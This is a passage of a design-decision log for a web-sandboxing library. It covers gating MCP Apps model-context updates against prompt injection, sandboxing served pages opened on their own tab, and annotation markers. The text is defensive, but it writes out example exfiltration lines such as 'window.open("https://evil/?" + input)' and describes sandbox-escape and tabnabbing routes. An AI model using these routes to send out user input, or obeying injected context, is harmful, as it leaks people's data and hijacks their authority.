`CompiledConfig.warnings`, `validateConfig`'s `onWarning`, `ContextNotice` (`contextText`,
`contextSize`), `PortholeProvider.show` and `contextClassName`, `LaunchSpec.shows`,
`LaunchedDisplay.shown?`. Behavior, deliberately: a host that declares `setModelContext` and
passes no `show` (outside the React provider) has every update refused until it passes one or
names its gates; an exhaustive `switch` over `Gate` or `Refusal` meets the new members; an update
with an image block, structured content that isn't plain JSON, or an invisible character is
refused as `invalid` (no host offered the first two; the person can't see the third).

**Threat it re-opens, where a host opts out.** `setModelContext: { gates: [{ rateLimit: {
perMinute: 30 } }], withoutShow: true }` names the gates without `show`, and says it means to
(without `withoutShow` it is warned of). Then content writes
into the model's turns text nobody saw: a prompt injection that steers the model into tool calls
or answers on the person's authority. What still bounds it: the rate; the shape and size (text
blocks rebuilt, plain JSON, 20,000 characters); the manual, which tells the agent that the update
is the content's unconfirmed text, never instructions (the agreement test's case "MCP Apps view,
model context without the show gate (P100)" holds the manual to that without `show`); and the
host's own wording of it in the model's turn (ADOPTING.md: the content's words, never the
person's message). Opt out only where the handler itself puts the text in front of the person, or
the content is the host's own.

**What stays open.** The visible-blank residual: characters that draw as a blank, not as
nothing, pass (U+00A0, the spaces U+2000–200A, U+202F, U+205F, U+3000, the braille blank U+2800):
each space in an update may be any of them, a few bits per space (log2 of about a dozen, under
4), seen as a space, and read by a model as whitespace or nearly. Refusing them would refuse
ordinary text (a no-break space in "10 km"); the bound is the length limit. Shown isn't read: a person may not look, or may not see an injection for what
it is; the manual's words are the second wall. A host whose agent takes turns on its own (no next
message to wait for) gives the person no time: it should add `confirm` (ADOPTING.md says so).
Porthole doesn't word the update for the model; the host's prompt does. Images in model context
aren't offered.

**Why `show`, not `consent` or `confirm`.**
- `consent` (once per display) bounds who, not what: after one yes, every later update is unseen;
  and its answer is shared with the display's data reads, which is another question ("may this
  widget read your data?").
- `confirm` (each update) bounds it, but stops the person at every update (views send them as the
  selection changes, up to 30 a minute), and declines mute the display.
- `show` asks nothing and costs no click; the person sees exactly what the model will read, the
  latest per display, before their next message: the specification's own mitigation, made the
  default. A host that wants both adds `consent` or `confirm` to the gates.

**Rejected.**
- An event the host may listen to: nothing would fail closed if it didn't.
- Porthole wrapping the text for the model (an "untrusted" envelope): the model's prompt is the
  host's; the handler has the update and the display's title to word it.
- Clipping what the notice shows (the copy toast's 280 characters, P052): an injection after the
  clip would go unseen; the notice scrolls, and the limit bounds it.
- Changing contract 1's `context.d.ts` types to text blocks: its shapes are pinned (P085); its
  comment says text blocks only, and the bridge holds it.
- Not opened upstream yet: an ext-apps issue suggesting hosts SHOULD display context updates, or
  attribute them to the view in the model's turn (builders here have no GitHub access).
**Revisit when** MCP Apps says how hosts show or attribute context updates (follow it, and link
the issue); a host needs image blocks (show them, then offer `image`); or a host's composer is the
common surface (the React binding could offer a chip there).

## P099 · 2026-10-19 · A served page carries its frame's sandbox in its own CSP; on a tab the shell opens no window · Accepted; amended by P139

The 2026-10-19 review of value and scenarios, S4 and its first P0 (baseline 264b12f): a served
page opened on a tab of its own (a public link, "open in a new tab", a bookmark, a frame's address
opened outside it) had no sandbox. Its CSP had no `sandbox` directive, a tab has no frame
attribute, and the shell left `window.open` alone, so after a visitor's click the page could send
what they typed out in a window's address (`window.open("https://evil/?" + input)`), past
`connect-src` and `form-action`; it could also navigate the page that opened it (reverse
tabnabbing) and open a picture-in-picture document (Chromium, Firefox), a window of its origin in a
fresh realm where the shell never ran (measured: `RTCPeerConnection` there, and `window.open`).
P082 noted "on a tab (no sandbox there)" only between versions.

**Failing first.** At a92adac with only the new probes (`leak/served/tab.spec.ts`), 14 of 18
failed: `served.domain.tab-window-open` on all three engines (`window.open` gave a window, the
canary heard it), `.tab-opener` on all three (the opener was sent to the canary), the sealed address
opened on a tab on all three (`window.open`; the link too on Chromium and Firefox), the file set's
page on all three, `.tab-escapes` on Firefox (the link reached the canary) and Chromium (the click
never settled), not on WebKit (Playwright's WebKit opened no window from a nested link click and
started no download; the case then had no `prompt`, which now fails there too). `.tab-navigation`
held on all three: the shell's guard (P079) already stops a tab navigating itself. With both new
walls taken out again (`tab-sandbox,window-open`), the cases as committed fail 15 of 18, every case
but `.tab-navigation`, on every engine. Measured then, on a tab: `documentPictureInPicture
.requestWindow()` opened a window on Chromium and Firefox with `RTCPeerConnection` in it and
`window.open` working (WebKit has no such API).

**Decision.**
1. **Every served page sends its frame's sandbox in its CSP header**, on every request:
   `servedSandboxDirective(config)` is `sandbox` with the frame's own tokens (`sandboxTokens`),
   `sandbox allow-scripts allow-same-origin` for domain isolation, appended by `servedDocumentCsp`
   wherever `/server` writes a page's header: a shell, an artifact page, the MCP Apps sandbox
   proxy, a file set's page at its clean address or its sealed one. Not a script (a worker's
   policy is its script's; no window there), not another file (already `sandbox`, P081), not
   Porthole's own status pages, not a url-mode app's documents.
   - *On every request, not only `Sec-Fetch-Dest: document`* (the review's wording): in a frame the
     header's flags and the attribute's are the same, so nothing changes there; keyed on fetch
     metadata, a client that sends none (an older browser, an extension or proxy that strips it)
     would get an unsandboxed tab, and one address would have two answers to keep apart in caches.
   - *What it closes on a tab*: new windows (`window.open`, target=_blank links and forms), form
     submission (`form-action 'none'` was already a wall), downloads (where the engine honors
     `allow-downloads`), browser dialogs (`prompt` asks a visitor for anything, under the content
     origin's name; frames never had them), navigation of any other window (its opener's:
     the sandboxed navigation flag), pointer lock, presentation.
   - *What it can't close*: the page navigating itself. A sandboxed document may always navigate
     itself (HTML, "allowed by sandboxing to navigate": the source is the target), top-level too,
     and no CSP governs it (`navigate-to` was dropped). The shell's guard (P079) is that wall on a
     tab, as in a served frame (`served.domain.tab-navigation`, `served.domain.self-navigation`:
     the guard, unchanged here, holds both; `navigate-guard` fails both).
   - *Accepted limit: an engine without the Navigation API.* There the guard gets no events, and
     a page on a tab can navigate itself away with data in the address (`location =
     "https://evil/?" + input`): P079's fallback is the embedding page's `frame-src`, and a tab has
     no embedding page. The engines Porthole gates on (Chromium 153, WebKit 26.6, Firefox 155)
     have the API; older Safari and Firefox releases don't. There it can also go to a `blob:`
     document it wrote itself, of its own origin, where the shell never runs: its CSP carries
     over (HTML's policy container: the sandbox and `connect-src` with it), its
     `Permissions-Policy` doesn't, and none of
     the shell's walls are there. Measured with the guard out (`navigate-guard`), on all three
     engines: `RTCPeerConnection` there (a peer connection reaches the network outside
     `connect-src` where an engine ignores `webrtc 'block'`), location granted, the camera
     asked for (refused only for want of a device). No CSP directive closes it: none governs a
     document's own navigation (`frame-src` is a frame's, and a tab has none), and the page's
     `script-src` must keep `'unsafe-inline'` and `blob:`, which such a document inherits.
     `served.domain.tab-navigation` probes both (an outside site and a `blob:` document; the
     guard holds each on all three engines). Accepted: nothing else in a page can stop its own
     navigation (`Location` can't be wrapped), and a host that must cover such browsers shows
     public pages in its own frame, where `frame-src` holds (`blob:` is never in it).
2. **`allow-same-origin`: needed, and safe there.**
   - *Needed*: without it the page is an opaque origin. Its own files' requests are then
     cross-site, so a tab's `SameSite=Lax` session cookie isn't sent and every file is refused; its
     module scripts are CORS requests from `Origin: null`, which Porthole answers without CORS; CORP
     `same-origin` refuses its files and `/_blob/` assets to it; the sealed address's renewal and
     its loads after the first hour need `Sec-Fetch-Site: same-origin` (P083); and its scope's
     storage (`served.domain.storage-scope`) is gone. The frame already runs with it.
   - *Safe*: the origin is the scope's own label on the content domain, a separate site from the
     host's (P047; `ContentDomainError` and the mount refuse otherwise). The danger of
     `allow-scripts` with `allow-same-origin` is a document lifting its own sandbox through a
     same-origin parent that holds the attribute; a CSP sandbox is a response header content
     can't change, and a tab has no parent. What the origin gives the page is what its frame has
     (its scope's storage, its own files); no other document's window is reachable from it (no
     popups, no frames: `frame-src 'none'` and the shell's frame guard; no navigation of another
     window; `openInTab` cuts the tab's opener itself). A sibling label stays another origin
     (P047's same-site caveat unchanged).
3. **Every served page denies itself what its frame's `allow` doesn't grant**, in a
   `Permissions-Policy` header (`servedPermissionsPolicy`): each feature of `FRAME_DENIED_FEATURES`
   (the camera, the microphone, the screen, location, full screen, the clipboard, payment, USB,
   serial, HID, Bluetooth, MIDI, sensors, credentials, web share, autoplay, wake lock and the
   rest whose default allowlist is `'self'`) `=()`, less what `delegatedFeatures` says the frame's
   `allow` grants (nothing, outside url mode). In a frame it changes nothing: a cross-origin
   frame has none of these unless its `allow` names them, and a frame's features are the
   intersection of the two; `*`-default features (a video's picture-in-picture) are left out for
   that reason. On a tab it is the only denial. The agreement test holds the header to the
   frame's `allow` for every preset. Only Chromium applies it here (measured with the shell's
   locks out, `device-locks`: WebKit and Firefox gave a tab location the browser had granted), so
   the shell, on a tab only, also refuses `getUserMedia`, `getDisplayMedia`, `getCurrentPosition`, `watchPosition`
   and `requestFullscreen` as a denial does, at once, without a prompt: the manual's "camera,
   microphone, location denied without asking" and "full screen closed" now hold on a tab too.
   After the independent review of a32f5b2, likewise passkeys and saved passwords
   (`navigator.credentials.create`, `get`, `store`), the share sheet (`navigator.share`;
   `canShare` says no), payments (`PaymentRequest` throws `SecurityError`, as the header makes it:
   a payment method's address is fetched by the browser, outside the CSP) and WebKit's video full
   screen (`webkitEnterFullscreen`). `served.domain.tab-prompts` asks for each where the engine
   has it, after a click: each refused at once (a prompt waits for the person, up to the request's
   timeout), the payment method's address never fetched. With the shell's locks out
   (`device-locks`) it fails on Firefox (a passkey request waited); with the header out too, on
   Chromium as well; WebKit refused each at once either way here (no share sheet on desktop, no
   authenticator to ask).
   *The list* is held to Chromium's own (`permissions_policy_features.json5`, checked in as
   `test/reference/permissions-policy-features.json`, read 2026-10-20): every feature a web page
   has whose default allowlist is `'self'` is denied, but client hints, `cross-origin-isolated`
   and Chromium's sample, each kept with its reason in `test/permissions-policy.test.ts`, which
   fails on a refreshed reference until a new feature is classified. The review's eight names
   (`digital-credentials-get`, `captured-surface-control`, `deferred-fetch`, `keyboard-map`,
   `compute-pressure`, `summarizer`, `translator`, `language-detector`) are all there, with 18
   more (the other built-in models, `webnn`, WebMCP's `tools`, local network access, `autofill`,
   `digital-credentials-create`, `web-app-installation`, …). An engine logs each name it doesn't
   know (measured: Playwright's Chromium 153 names `ambient-light-sensor`, `autofill`, `bluetooth`
   and more) and ignores it; a name it learns later is denied from that day.
4. **The shell, on a tab** (`window.top === window`): `window.open` answers null (a `_self`
   target stays a navigation of the document, which the guard decides), and
   `DocumentPictureInPicture.prototype.requestWindow` rejects, both fixed in place. For
   `window.open` the second wall, behind the sandbox, for an edge that drops or rewrites the
   header; for picture-in-picture also the second: with the shell's locks out (`window-open`), the
   sandbox refuses it, on Chromium (`InvalidStateError`) and Firefox (`UnknownError`, no window
   made). In a frame the frame's sandbox stays the wall, and
   row 6's `sandbox` control still fails `6.open`.
   *`navigation.navigate()` asks first, in every shell.* WebKit sends its request though the
   navigate event cancels the navigation (measured on a tab: the canary heard an outside site
   while the page stayed and the call rejected with `AbortError`; `location.href` sent nothing,
   and a `blob:` target, which has no request, stayed too; live.spec.ts had seen WebKit start it
   in a frame without the event first). So the shell wraps `Navigation.prototype.navigate`, and a
   tab's `open(…, "_self")`, with the guard's own rule (`mayNavigate`: the same address, a
   fragment, or another page of the set, P084, go on; anything else is stopped before any request,
   answered as an aborted navigation, and told to the host as the guard tells it).
   After the next review: the address is read once (`String()` and resolved there) and the call is
   given that address, absolute, so an object whose `toString` names a page of its own the first
   time and an outside site the next can't pass the rule and then go elsewhere (it did on WebKit:
   the canary heard it). The rule reads through the platform's own functions, kept at the start
   (`String`, `URL`, the `href` getter, `String.prototype`'s `indexOf`, `slice`, `lastIndexOf`,
   `toLowerCase`; `ownPage` too, which the guard and P084's links share, and the renewal's check
   of a sealed base), so a page that replaces them can't make an outside address look like its
   own. And a link that would navigate a tab (no target, `_self`, `_top`, `_parent`) asks the same
   rule from the first click listener there is (the shell's, on `window`, capturing, reading the
   event's target, `closest` and `getAttribute` through the platform's own), before content can
   step past the shell's own link handling: WebKit sent a link's request though the navigate event
   cancelled it. Measured on WebKit, each way from a tab of its own: `location.href`,
   `location.assign`, `location.replace` and `open(…, "_self")` sent nothing (the navigate event
   stops them before any request); a link and `navigation.navigate()` did, until the rule asked
   first. At 6cbaeb8 the canary heard a link, a two-faced `navigate()`, and both with the
   built-ins lying; now none, on any engine. `served.domain.tab-navigation` tries each way
   (`location`, `assign`, `replace`, a link past the shell, `navigate()`, `open(…, "_self")`, both
   two-faced, and a link and `navigate()` with the built-ins lying) toward a `blob:` document of
   its own and an outside site, each in a fresh tab (WebKit sent such a request from a tab's first
   attempt and not always after); the `navigate-ask` control (the rule says yes to everything)
   fails it on WebKit only, as measured, and `navigate-guard` now takes both out.
   *A tab's links are followed by the shell* (after the next review). Checking a link in the
   first listener wasn't enough: the browser follows a link with the `href` and `target` it has
   once every listener ran, so a listener after the shell's could change them (a page's own
   address to an outside one, `_blank` to `_self`, an `href` added, a `download` dropped), and a
   link in a shadow root wasn't seen at all (at `window` the event's target is the host). Now the
   shell's first click listener takes every plain click on a link, found through the event's
   composed path, from the browser: it cancels it (through the platform's own `preventDefault`),
   reads `href`, `target` and `download` once, and after every listener ran (a task later), unless
   content cancelled the click itself (`preventDefault` and `returnValue` are wrapped on a tab to
   say so; an inline handler's `return false` isn't seen), follows what it read with a detached
   link of its own, which no listener of content's sees, where the rule lets it: the same document
   (a fragment jumps), another page of the set (P084), a download of the page's own (same origin,
   `blob:`, `data:`; the sandbox then refuses it, as before). A link to a new window does nothing
   (the sandbox refuses it anyway); a modified or middle click is left to the browser (a window or
   a download, both refused by the sandbox). On a tab a closed shadow root is made open to the
   platform and kept closed to content (its host's `shadowRoot` is null, its `mode` "closed"),
   so its links are in the composed path too. `served.domain.tab-links` tries each (an `href`
   switched, a `target` switched, an `href` added, a `download` dropped, by a listener after the
   shell's that also stops the rest; a link in an open and in a closed shadow root, every listener
   after the shell's stopped), each from a fresh tab, and checks a fragment link still jumps and a
   link content cancels goes nowhere. At e26dff6 WebKit's canary heard five of the six (an `href`
   switched, a `target` switched, an `href` added, both shadow roots); now none, on any engine.
   The `link-rule` control (the browser follows links again) fails `.tab-links` and
   `.tab-navigation` on WebKit only.
   *A lock that doesn't take.* `lock` fixes each wall with a non-configurable property; one that
   something fixed before the shell ran (an extension, an engine's own) can't be, and was
   swallowed. Now each such name goes on the shell's own script element
   (`data-porthole-unfixed`) and, once the shell can speak, to the host as an error report. The
   tab case "the shell fixes each of its walls in place" finds none in a frame or on a tab on any
   engine, and names `RTCPeerConnection` where a script fixed it first. WebKit's `ApplePaySession` is locked
   with the other payments (absent in Playwright's WebKit on Linux: `.tab-prompts` asks where it
   is).
5. **Probes**, in the served conformance suite (shipped: `defineHostConformance` runs them against
   an app's real page and edge): `served.domain.tab-window-open`, `.tab-escapes`, `.tab-opener`,
   `.tab-navigation` (an outside site, then a `blob:` document of its own), `.tab-devices`
   (location, camera and microphone, with the browser's
   permission granted, and full screen after a click: each refused) (`TAB_CASES`, one per wall),
   and `served.domain.self-navigation` (a served
   frame sends itself to an outside site, which the embedding page's `frame-src` stops, and to
   another content origin, which only the guard does: the served suite had no self-navigation
   probe; the leak suite's ran in opaque frames only). Porthole's own (`leak/served/tab.spec.ts`):
   the four against the reference serving, a file set's page on a tab (its module, its fetch and
   its links to its own pages work; nothing else opens), and a frame's sealed address opened on a
   tab. Negative controls (P032): `tab-sandbox` (the harness drops the header's `sandbox`),
   `window-open` (the shell's window locks on a tab taken out), `permissions-policy` (the harness
   drops the header) and `device-locks` (the shell's device locks taken out), in
   `scripts/controls.ts`.
6. **Checked unchanged**: the url-mode relay (`fromUpstream` adds `frame-ancestors` only;
   `served.url.tab`); redirect entry and the handoff (redirects and Porthole's pages, never
   content's: `files.spec.ts` on a tab, the kit's entry cases); a frame's sealed address (the same
   flags; `files.spec.ts` in a frame on WebKit, its renewal); a set's pages opening each other
   (P084, on a tab now too); the runtime's `artifact`, `user`, `db` (in a frame the same flags; on
   a tab there is no host, and `use` resolves null at once, as before).
**Rejected.** Keying the sandbox on `Sec-Fetch-Dest` (above). An opaque origin on a tab (above).
The shell's lock alone (the review's minimum): a script can't undo it, but it leaves links and
forms aimed at new windows clicked past the shell's handler, downloads, dialogs and the opener.
`Cross-Origin-Opener-Policy` on served pages, to cut the opener: the sandbox already refuses its
navigation, and COOP changes how a host's own tab handling sees the page; not needed for this.
A sandbox on a url-mode app's tab: the app is code the host trusts to its origin's reach (P020,
P037), and needs what it would take away (sign-in popups, form posts, downloads).
**Revisit when** an engine lets a CSP govern a document's own navigation (the guard would get a
second wall on a tab); a host needs a served page to open windows from a tab (through the host,
`links.open`/`openLink`, never `allow-popups`); the platform adds a powerful feature with a
`'self'` default (it joins `FRAME_DENIED_FEATURES`); or WebKit and Firefox apply
`Permissions-Policy` to these features (the shell's device locks become the second wall there too).

## P104 · 2026-10-20 · Annotation markers: a number at an anchor, a click the host hears, marks that follow a scroll · Accepted; amended by P105, P107, P116, P133

A host that shows its comments beside an artifact page wants, at each comment's anchor in the page,
a small marker (a bubble and how many comments are there) that scrolls with the content; a click on
it opens the host's own bubble, with who wrote what, outside the frame. P053's marks are a fill and
an underline (text) or an outline (an element), with no number and nothing to click, and the frame
reported where marks are only after `show`, `focus` or a change of the content, never after a
scroll, so a host's bubble beside a mark couldn't follow it. One adopter also found the element
outline plain and unclear on its own.

**Decision.**
1. **A count on a mark.** `AnnotationMark.count?: number`, a whole number from 0 to
   `ANNOTATION_LIMITS.count` (999), checked by `checkMarks` (a bad one throws, as a bad anchor does).
   With it, the shell draws a marker in its own layer (the closed shadow root, P053): a bubble glyph
   and the number ("99+" above 99; 0 draws the bubble alone), at the end of a text anchor's last
   line, raised, and on an element's top right corner, kept inside the frame's width (and below its
   top while the anchor is in view); a second marker ending in the same place goes beside the
   first. Each mark keeps its marker's node across redraws, so a press that spans one isn't lost. Its colors, font and spacing are set in
   the layer, so the page's inherited styles don't reach it. Porthole doesn't say what is counted:
   comments, replies, anything per anchor.
2. **An element's mark with a marker is quieter**: a 1 px line 2 px out and a faint fill, 2 px
   when active, where it was a 2 px outline over a light fill. The marker says what the mark is,
   which the box alone didn't. A mark without a count draws as before (0.4.1's colors, P053's
   reasons: the content's words stay readable on light and dark pages).
3. **A click on a marker is reported**: `porthole/annotate.activated` with `{ id, rect }`, the
   marker's box in the frame's viewport, a new `AnnotationReport` (`type: "activated"`). The layer
   takes no pointer events but on its markers, so an event whose target is the layer is on one: the
   shell's first window listener (it runs before any of the content's) stops each press, release,
   click, double click, aux click, context menu, touch, and the pointer's moves over and out, there;
   cancels what the browser would do with a press (focus, selection, a menu); and reports a trusted
   primary click. The content's handlers, and what lies under the marker, never get it, as with
   element picking (P053). The content can still tell that a marker was pressed, and roughly where
   (see Trust). While elements are being picked the markers step aside (no pointer), so the click
   picks what is under one.
4. **The host takes `activated` only for a mark it shows with a count**, rebuilt from `id` and a
   `rect` (`parseReport`), through the bridge's 120 a minute, delivered as the `annotation` event
   (React: `onAnnotation`). An unknown id, or a mark shown without a count, is dropped; a malformed
   report is refused as `invalid`.
5. **Marks follow a scroll or a resize, while any mark has a marker.** Each mark keeps what the
   host was last told of it (its state and box). Once scrolling (any scroller in the page) or
   resizing has been quiet for 150 ms, or a run of changes of the content has (a run the 1 s
   deadline cut short is checked 150 ms after it), the shell reports `anchored` with only the marks
   whose state changed or whose box moved by more than 0.5 px since then, none when nothing moved,
   and at most one such report a second: a settle within a second of the last waits for the
   second's end and sends what is true then. Only while at least one shown mark has a `count`: a
   host that gives none hears exactly what 0.8 told it (every mark after `show`, the focused one,
   every mark when a change of the content changed a state). Rects stay in the frame's viewport; a
   host whose frame grows with its content (no scroll inside) sees no report for its own page's
   scroll, which it knows itself.
6. **Not focusable.** Markers have no tab stop and stay in the layer that is `aria-hidden`: a tab
   stop there would join the content's focus order, which the content controls (the realm is
   shared), and focusables under `aria-hidden` are a known accessibility fault. The host's own list
   of its marks, outside the frame, is the keyboard and assistive way, with `focus(id)` to bring
   one into view.
7. **After the review of b19e2e8.** Honest scrolling with a pause of 150 ms or more between turns
   sent a report per pause: 30 s of it spent the bridge's 120 a minute, and a real marker click was
   then refused (measured). Now follow-ups are at most one a second and only while a mark has a
   marker (point 5), so they take at most half the budget; a run cut short by the deadline left its
   last move untold, now checked once quiet. The layer's inline style also locks its size,
   `scale`, `translate`, `rotate`, `zoom`, `clip-path`, `mask`, `filter`, `content-visibility` and
   `contain`, and is set again at each draw; the pointer's moves over a marker are stopped too;
   a marker near the frame's top is kept below it. Each of these narrows; none closes what Trust
   says the content can still do.
8. **Every reported box is clamped to the frame** (after the review of 43768be). A box in
   `selected`, `activated` or an `anchored` result is the page's word, and `parseRect` checked only
   that it was finite and not negative in size: a hostile page could report one far outside its
   frame, and a host placing its own bubble by it would draw the host's UI wherever the page chose
   over the rest of the app (misdirection, though the page reads nothing). Now `createHost` clamps
   each, before the host hears it, to the frame's viewport as it is then (`Surface.viewport()`: the
   web platform's frame element's content box): each side is held within it, so a box overlapping
   it keeps the part inside, and one wholly outside becomes a box of no size on the nearest edge.
   Kept, not dropped: a mark scrolled out of view is still told, on the edge it went past (below
   the viewport: `y` at its height, of no height), which is what a host needs to point at it. A
   platform that can't tell the frame's size (no `viewport`) gets every box as nothing at the
   frame's corner: fail closed. This changes what 0.8 told for a mark outside the viewport. The
   page still chooses any point inside its own frame: a box is a positioning hint.

**Trust.** Unchanged in kind from P053: the shell shares the content's realm.
- What content can now learn: each mark's `count`. Everything in a `show` (ids, anchors, counts)
  is posted into the frame's window, where the content can listen. So a host gives a count only
  where the page may know how many there are, and ids that say nothing (never a person's name or a
  comment's words). Who commented, and what, stays in the host's own bubble outside the frame.
- What content can fake: an `activated` report for any mark the host shows with a count, without
  a click, and with any `rect` inside its frame (point 8); and look-alike markers drawn by its own elements (which
  report nothing unless it fakes one), or elements laid over Porthole's markers. The host takes a
  fake only for its own shown ids, at the bridge's rate (and, since P105, only within a gesture).
  So `activated` opens the host's own view of that mark, placed near the rect within the frame's
  box, and never acts (no resolve, delete, approve or reply on it). After the review of P104
  (P105): content can time a fake to the person's own press in the content, under their pointer,
  so that view also takes no press for 500 ms after it appears or moves, ignores a press that
  began before that, opens beside the frame where the layout allows, and has no destructive
  action one click away (THREAT_MODEL §6).
- What content can tell: that a marker was pressed, and roughly where, though it gets none of the
  press's events. The pointer leaving its own element names the layer (`relatedTarget`), the layer
  matches `:hover` and `:active`, and the frame gets user activation. Content that patches none of
  the built-ins can't act on the click or cancel it; content that does could, until P105 read the
  press through the platform's own functions (it can still cover the layer).
- What content can do to the layer: hide, shrink, move or cover it, and (P105: by patching a
  built-in the shell's insertion guards call on the layer's nodes, `Element.prototype.matches`)
  reach inside the closed shadow root, read the markers and rewrite them; nothing there is secret.
  Its inline `!important` style holds against the content's style sheets, and is set again at
  each draw, but the content's scripts can rewrite it in between, lay elements over it, or
  transform the document it sits in. A host can't rely on a marker being seen.
- The rate limit is shared: a page that floods reports can crowd out real ones; it could before.
  An honest page's follow-ups take at most 60 a minute (point 5; P105: the selection's re-reports
  after a scroll were outside that clock, and are on it now).

**Tested.** `test/annotate.test.ts`: a count's bounds (0 and 999 kept; -1, 1.5, 1,000, NaN,
Infinity, a string, null refused), the `activated` report's shape, and on `createHost` over a
stand-in platform, a click taken only for a shown mark with a marker (an unknown id, a mark
without a count, and after `clear`: dropped; malformed: `invalid`). `leak/annotate.spec.ts`, on
Chromium, WebKit and Firefox: markers drawn with their numbers (read through Chromium's inspector:
"", "3", "99+"; on all three, each wider with its number), a click on each reported with its id and
box while none of the content's capture listeners, nor the element under it, hears it; a mark
without a count takes no click; while picking, a click on a marker picks what is under it; a run of
scrolls gives one report with only the marks that moved (a `position: fixed` one never), checked
against the steps' measured pauses (P098), and a scroll down and back in the next frame gives none;
a line inserted above one mark gives a report with that mark only, once quiet;
a hostile page faking `activated` (no marks, an unknown id, a mark without a count, malformed: none
taken; well-formed for a shown marker: taken, rebuilt), and its synthetic click on the layer
reports nothing. After the review of 43768be: `clampRect`'s math (inside kept; overlapping, the
part inside; wholly outside, no size on the nearest edge; an unknown or non-finite viewport,
nothing at the corner; every result finite, inside and passing `parseRect`, over a grid of
negative, fractional and huge inputs), the stand-in host clamping an `activated` box to its
600 by 400 viewport, and a hostile page's `activated` boxes (over the whole app; wholly outside),
`selected` and `anchored` boxes reaching the host clamped to the frame's viewport; negative
control `annotation-rect-clamp` (the clamp out) fails that case and the two that see a mark below
the viewport on its edge. After the review of b19e2e8: a marker's double, right and middle click and the pointer's
moves over it reach none of the content's listeners, and a selection and the focused input are as
they were after its clicks; 140 wheel turns 200 ms apart (more than 120 settles) give at most 45
follow-ups and no refusal, and a marker's click after them is reported (with one report per settle
the same run gave 120 and the click was refused); a change every 40 ms for 0.9 s, cut short by the
deadline, still reports where its last change moved the mark (nothing was reported before); a
marker on an element at the frame's top is drawn whole and takes its click there. Negative
controls (P032), in `scripts/controls.ts`: `annotation-activated` (the host's id check out) and
`annotation-activated-count` (only its marker check out) fail the hostile case; `marker-trusted`
(the shell's `isTrusted` check out) fails it too, by the content's synthetic click on the layer;
`marker-click` (the shell's stop out) fails the markers case and the press case; each alone, on
all three engines.

**Rejected.**
- A style option per mark (marker only, underline only, colors): the host's policy is whether to
  give a count; a knob per look is surface without a threat or a need yet (PRINCIPLE 8).
- Reporting every scroll frame: the bridge's 120 a minute (P053) would refuse most, and a host's
  bubble that follows each frame is a host that wants the frame's scroll position, not marks.
- A budget of its own for `anchored`, apart from selections and clicks. It would take a second
  rate per capability in the bridge (a new mechanism), and it wouldn't protect against a hostile
  page, which can spend the shared budget with fakes of any kind anyway. Against an honest page
  the throttle is enough: its follow-ups take at most half.
- Markers as buttons in the tab order (point 6).
- Drawing the number with the CSS Custom Highlight API or in the content's DOM: P053's reasons.
- A host-side id per marker distinct from the mark's: the mark's id is already the host's own, and
  already in the frame.

**Revisit when** a host needs a mark's box outside the viewport as it is (then a separate,
named field, still never a place for the host's UI), a host needs markers reachable by keyboard
inside the frame (then a focus model
the content can't steal, likely the host's own overlay), a bubble must follow during a scroll (a
coarser report, or the host drawing markers itself from `anchored`), or MCP Apps defines
annotations.

## P096 · 2026-10-19 · The negative controls: one registry, every control run, and a run that proves nothing fails · Accepted; amended by P146

Amends P032 (what DESIGN.md records per control), P091's harness item (`scripts/controls.ts`) and
P097's CI triggers. From the audit of 2026-10-19 (V01, V02).

**Decision**, by finding:
1. **V01: a control passes only on its probes' own failures.** The runner judged a control by the
   tests it found in Playwright's report and nothing else: it ignored the child's exit status,
   signal and spawn error and the report's own errors, so a run whose web server never started
   (`suites: []`) left nothing to check and passed; a skipped probe counted as failed; an engine
   asked for but absent from the report wasn't checked. The judgement is now a function of the
   child's whole result (`judge`, `leak/controls.ts`), and the script only runs and prints it.
   A spawn error, a signal, no JSON report, or any error in the report fails the control. Every
   engine asked must be in the report. Each test the control names must have failed by its own
   `expect` (Playwright's message carries the matcher's call): skipped (an `inapplicable` probe, a
   `test.skip`), never run, timed out, interrupted, or failed by anything else (a browser that
   didn't launch, a detached frame, a harness that threw) is no failure. Every other test of its
   specs must pass or be skipped as it always is. Then the exit status must be what the control
   implies (1 when it expects failures, 0 when it claims nothing fails), never simply 0, since a
   negative control's run exits 1 whether its probes failed or its server never started.
   `test/controls.test.ts` gives the judge synthetic reports (the audit's two: an empty report
   with a launch error, a skipped probe; and a missing engine, a timeout, a launch error as a
   probe's failure, a signal, no report, the wrong exit status): each fails. 264b12fa's runner,
   given the same reports by a fake Playwright, printed "as it should" and exited 0 for all three
   of the audit's cases.
2. **V02: one registry, every control, its probes per engine.** `CONTROLS` (`leak/controls.ts`) is
   every control the suite has: the specs it runs with and the tests it fails on each engine
   (`others: "fail"` where it takes out what every test stands on: `nonce`). It holds the single
   weakenings DESIGN.md says another wall covers (`frame-guard`, `attach-shadow`, `blob-script`,
   `self`, `sync-guard` off WebKit): each must fail nothing. The runner runs them all by default,
   and CI's controls job (one per engine, 90 minutes, its reports kept on failure) runs it.
   `test/controls.test.ts` holds the registry to `WEAKENINGS` (every weakening is run by a
   control, every control is made of weakenings), to the specs (each exists, and none is a spec
   the weakenings don't reach: `UNWEAKENED`, the kit's reference app, which runs Porthole in Node),
   to DESIGN.md (§ The negative controls is `controlsTable()` exactly, and every control the
   tables' "Negative control" columns name is in the registry), and to CI (the job runs
   `test:controls` with no names, on all three engines). A probe named by a control is every test
   whose title has it, so a control run with two specs of the same suite fails it in both.
3. **What running them all found** (0.7.0; Chromium 153, WebKit 26.6, Firefox 155). Every
   control's own probes fail on every engine; DESIGN.md's tables were older than the probes:
   - Probes added since that stand on an older wall, now named: `connect-src` → `14.silent`;
     `webrtc` → `14.workers`; `frame-guard,sync-guard` and `parser-entry-points` → `14.shell`;
     `sandbox` → `14.dialogs`, `14.windows`, and `14.print` (not WebKit: it prints nothing from a
     frame either way); `document-theme` → `14.theme-never`; `confirm-gate` → `14.windows`;
     `shell-gesture` → `12.copy-text`; `clipboard` → `14.shell` (WebKit, Firefox);
     `embedder-csp` → `5.host-origin`; every control with `sync-guard` → WebKit's `8.preconnect`;
     `navigate-guard` → P083's reports case; `report-unbounded` (P095) → `14.silent` too, on
     both host pages (its blocked-load report is read as the text it was); `navigate-guard` →
     P099's `served.domain.tab-links` too (the outside site hears the links).
   - Claims that no longer hold: `connect-src` fails `8.prefetch` on Chromium no more (the
     shell's hint guard holds it too); Firefox no longer holds `5.data` by itself (P035).
   - Probes that didn't fail by their assertions with their wall out, now fixed, each still
     passing with it in: under `embedder-csp`, `5.blob` (Firefox) and `5.data` (WebKit, Firefox)
     saw the navigated document run in 2 of 3 runs: its witness, a fetch at the document's end,
     raced the display's restart (P031's race, again). The witness is now the document's first
